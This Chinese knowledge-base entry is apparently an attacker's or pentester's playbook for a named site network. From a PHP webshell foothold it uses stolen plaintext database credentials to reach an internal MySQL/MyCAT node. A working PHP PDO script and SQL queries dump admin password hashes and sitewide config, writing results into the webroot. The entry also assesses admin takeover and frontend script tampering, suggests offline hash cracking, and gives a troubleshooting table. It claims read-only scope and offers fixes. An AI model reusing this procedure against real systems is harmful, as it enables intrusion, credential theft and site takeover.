# maomi 站群生产库只读内容面取证（maomiav / xinmm）

> 定位：本条不是"口令怎么拿到"，也不是"能连上多台 DB"。
> - kb 1030 `mysql-cluster-env-credential-cross-host-reuse-root`：一组 .env 口令在内网三台 MySQL 横向复用（连接层）；
> - kb 836 `simpleapi-config-database-php-to-internal-mysql-dba`：config/database.php 明文口令 → PHP PDO 兑换 + SHOW GRANTS 判 DBA（明确只读元数据、不取值）；
> - **本条 = 第三层：连上之后真正读到的数据面**——后台管理员哈希、Laravel-admin 账号、以及全站 config 键值表（统计脚本域名/域名池/公告/轮播/短信 key）。
>   它回答的是"这次泄露到底值多少"：能接管哪个后台、能改哪张表让站群统计脚本变样。

## 1. 前置条件

- 立足点（本例：`http://<JUMP>/excel/x.php` 的 PHP 会话，`uid=1000(nginx)`），且到 `192.168.100.141:3306` 通。
- 明文凭据来源（实证，不是字典）：
  - `/home/mm_stat/config/database.php`
  - `/home/backend/admin/config/database.php`
  - 同机 `.env`（多段，见 kb 1030 / kb 836）
- 目标库形态：MySQL 5.7，`192.168.100.141` 为 MyCAT 前置节点（`hostname=mycat-node`），库：`maomiav` / `xinmm` / `mmpic` / `test*` / `repl_test`。
- 纪律：只 `select` / `show` / `information_schema`；不 update/insert/delete、不建用户、不导出 PII 明文、不把口令或哈希原值写进交付物。

## 2. Step 1 判 ACL + 兑换（PDO，无客户端也能做）

从**立足点**发起（DB 按来源 IP/网段授权，从本机/公网连必然 1130）：

```php
<?php
// /tmp/arx_db_content.php —— 只读内容面取证
$H = getenv('DBH'); $U = getenv('DBU'); $P = getenv('DBP'); $D = getenv('DBD');
$pdo = new PDO("mysql:host={$H};port=3306;dbname={$D};charset=utf8", $U, $P,
  [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION, PDO::ATTR_TIMEOUT => 5]);
echo "=== {$U}@{$H}/{$D} CONNECT OK\n";
$q = function ($sql) use ($pdo) {
  echo "--- {$sql}\n";
  $st = $pdo->query($sql);
  while ($r = $st->fetch(PDO::FETCH_NUM)) echo '  ' . implode(' | ', $r) . "\n";
};
$q('SELECT user(),version(),@@hostname');
$q('SHOW GRANTS FOR CURRENT_USER()');
```

调用（口令走环境变量，避免 `$ & ! '` 被 shell/framework 吃掉）：

```bash
DBH=192.168.100.141 DBU=maomi DBP='<REDACTED>' DBD=maomiav \
  /usr/bin/php /tmp/arx_db_content.php > <WEBROOT>/excel/db_audit.txt 2>&1
```

判据（本例回显）：

```
=== maomi@192.168.100.141/maomiav CONNECT OK
  maomi@192.168.100.206 | 5.7.x | mycat-node        # 来源 = 立足机内网 IP
  GRANT ALL PRIVILEGES ON *.* TO 'maomi'@'192.168.100.%'
```

`ALL PRIVILEGES ON *.*` ⇒ 读面覆盖全部库，写面也是全库（本条**不写**，仅作定级依据）。

## 3. Step 2 先摸表结构，再按表取内容（不要盲 select *）

```sql
-- 表规模 / 是否有管理面表
SELECT table_name, table_rows, table_comment
FROM information_schema.tables
WHERE table_schema='maomiav' ORDER BY table_rows DESC;

-- 敏感列定位（表名线索：admin/user/config/domain/notice/ads/banner/navs/menu/role）
SELECT table_schema,table_name,column_name,column_type
FROM information_schema.columns
WHERE table_schema IN ('maomiav','xinmm')
  AND column_name REGEXP 'pass|pwd|salt|code|token|key|secret|url|domain';
```

本例 `maomiav` 共 **56** 张表，管理面与配置面如下（复现时先 `desc` 再取，字段可能随版本增删）：

| 库.表 | 关键字段 | 内容性质 |
|---|---|---|
| `maomiav.admins` | `id, username, password, code, status, role_id` | 后台账号；`password` 为 32 位 MD5，`code` 是独立 salt 列 |
| `maomiav.role` / `menu` | `id, name, ...` | 后台角色与菜单（可还原后台功能面） |
| `maomiav.config` | `id, name, value` | **全站键值配置**：`web_site_title`、`roads` / `site1_roads`（统计脚本域名）、`tongji`、`ad_domain`、`custom_url`、`sms_key`… |
| `maomiav.domain` | 域名池 | 站群域名列表 |
| `maomiav.notices` / `ads` / `banner` / `navs` | 公告 / 广告 / 轮播 / 导航 | 前台可渲染内容面 |
| `xinmm.admin_users` | `id, username, password` | Laravel-admin 账号，`password` 为 `$2y$10$` bcrypt |
| `xinmm.admin_roles` / `admin_menu` / `admin_permissions` | — | Laravel-admin 权限全套 |

## 4. Step 3 取「影响面证据」（只读，值脱敏）

```sql
-- 后台管理员（33 行，本例）
SELECT id, username, password, code, status, role_id FROM admins ORDER BY id;
--  1 | admin   | <MD5_REDACTED> | <SALT_REDACTED> | 1 | 1
-- 37 | <user>  | <MD5_REDACTED> | <SALT_REDACTED> | 1 | 1

-- 全站配置（键值对，直接给出统计脚本/域名池/入口）
SELECT id, name, value FROM config ORDER BY id;
-- web_site_title = <站点名>
-- roads / site1_roads = [<统计域1>, <统计域2>, ...]     ← 站群统计脚本落点线索
-- tongji / ad_domain = <统计/广告域>
-- custom_url = <客服/入口链接>   sms_key = <REDACTED>

-- 新站后台（Laravel-admin）
SELECT id, username, password FROM admin_users ORDER BY id;
-- 100+ 行，全部 $2y$10$ 开头（bcrypt），无 MD5 弱哈希面

-- 应用侧连接来源（验证不是孤岛实例）
SHOW PROCESSLIST;
-- 见应用客户端 192.168.100.176 连 xinmm
```

判据：
- `admins` 行数 ≥ 1 且存在 `role_id=1` 超管 → 后台接管面成立；MD5 32 位 + `code` 盐列 = 可离线构造字典（**不做在线爆破**）。
- `config` 表能按 `name` 命中统计/域名类键 → 站群「统计脚本改哪」的直接输入，也是写入面的落点（改这一张表即可影响全站前台加载的 js）。
- `admin_users` 全 bcrypt → 不要浪费时间做哈希爆破，转「口令复用/重置入口」路线。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `FAIL [1045] Access denied` | 口令含 `$ & ! '` 被 shell / PHP 配置吞掉：改环境变量、base64 包裹；确认用对了那一段（一个 config 文件常有多段，maomiav/xinmm 口令可能不同） |
| `FAIL [1130] Host ... is not allowed` | 账号授的是具体来源（如 `'maomi'@'192.168.100.%'`）：必须从立足点发起，别从公网直连 |
| `FAIL [1049] Unknown database` | 该账号对目标库无权限或 MyCAT 未映射该库：去掉 `dbname` 先 `SHOW DATABASES` |
| `FAIL [2002] getaddrinfo failed` | 立足机无公网 DNS（失败的是云域名）：用 IP，试一次即停 |
| `could not find driver` | PHP 未装 `pdo_mysql`：改用目标自带 `mysql` 客户端或 python pymysql |
| `SHOW GRANTS` 只到 `ON <单库>.*` | 不是实例级，按整库读写定级，别写成 DBA |
| MyCAT 回 `unknow database` / 排序异常 | 前置节点对跨库聚合支持有限：逐库查，别用跨库 join |

## 6. 边界与交付口径

- 只读：`select`/`show`/`information_schema`。不 update（包括不改 `config` 里的统计脚本）、不建用户、不导出 PII、不碰 `users` 大表。
- 报告里：口令写 `<REDACTED>`；管理员哈希只写「存在 / 行数 / 哈希形态（MD5+salt 列 vs bcrypt）」，不落原值；salt 亦视同凭据。
- 进 `config` 表取到的统计脚本域名，只作为「站点如何引统计」的线索记录；真正的改脚本动作应在授权范围内单独评估。
- 修复建议：连接串改环境变量/密钥管理；撤销 `*.*` 与跨库授权，按库最小权限；后台密码改 bcrypt/argon2 并去掉独立 salt 列；轮换已泄露口令；web 目录不留回读用的临时输出文件。
